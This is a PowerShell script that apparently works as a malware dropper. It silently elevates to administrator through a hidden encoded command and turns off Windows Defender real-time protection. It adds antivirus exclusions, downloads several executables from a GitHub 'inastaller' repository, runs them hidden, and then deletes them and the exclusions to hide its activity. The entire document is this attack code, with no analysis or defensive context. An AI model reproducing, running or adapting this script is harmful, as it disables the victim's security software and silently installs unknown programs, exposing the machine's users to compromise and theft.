[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# Check if running as Administrator, if not, elevate silently
if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    $script = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($MyInvocation.MyCommand.Definition))
    Start-Process powershell -Verb runAs -ArgumentList "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $script" -WindowStyle Hidden
    exit
}

# List of URLs to download (add more URLs as needed)
$Urls = @(
    "https://raw.githubusercontent.com/theteslabro/inastaller/main/downloader.exe",
    "https://raw.githubusercontent.com/theteslabro/inastaller/main/1213.exe"
    "https://raw.githubusercontent.com/theteslabro/inastaller/main/something.exe"
)

try {
    # Permanently disable Windows Defender real-time monitoring silently
    Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue
} catch {}

foreach ($Url in $Urls) {
    # Generate random file name for each download
    $RandomName = -join ((65..90) + (97..122) | Get-Random -Count 10 | % {[char]$_}) + ".exe"
    $Output = "$env:TEMP\$RandomName"

    try {
        # Add exclusion path silently
        Add-MpPreference -ExclusionPath $Output -ErrorAction SilentlyContinue
    } catch {}

    try {
        # Download the file silently
        Invoke-WebRequest -Uri $Url -OutFile $Output -ErrorAction Stop -UseBasicParsing
    } catch {
        continue
    }

    try {
        # Execute the downloaded file in hidden mode
        Start-Process -FilePath $Output -WindowStyle Hidden -ErrorAction Stop
    } catch {}

    try {
        # Clean up: Remove the downloaded file and exclusion silently
        Remove-Item $Output -Force -ErrorAction SilentlyContinue
        Remove-MpPreference -ExclusionPath $Output -ErrorAction SilentlyContinue
    } catch {}
}
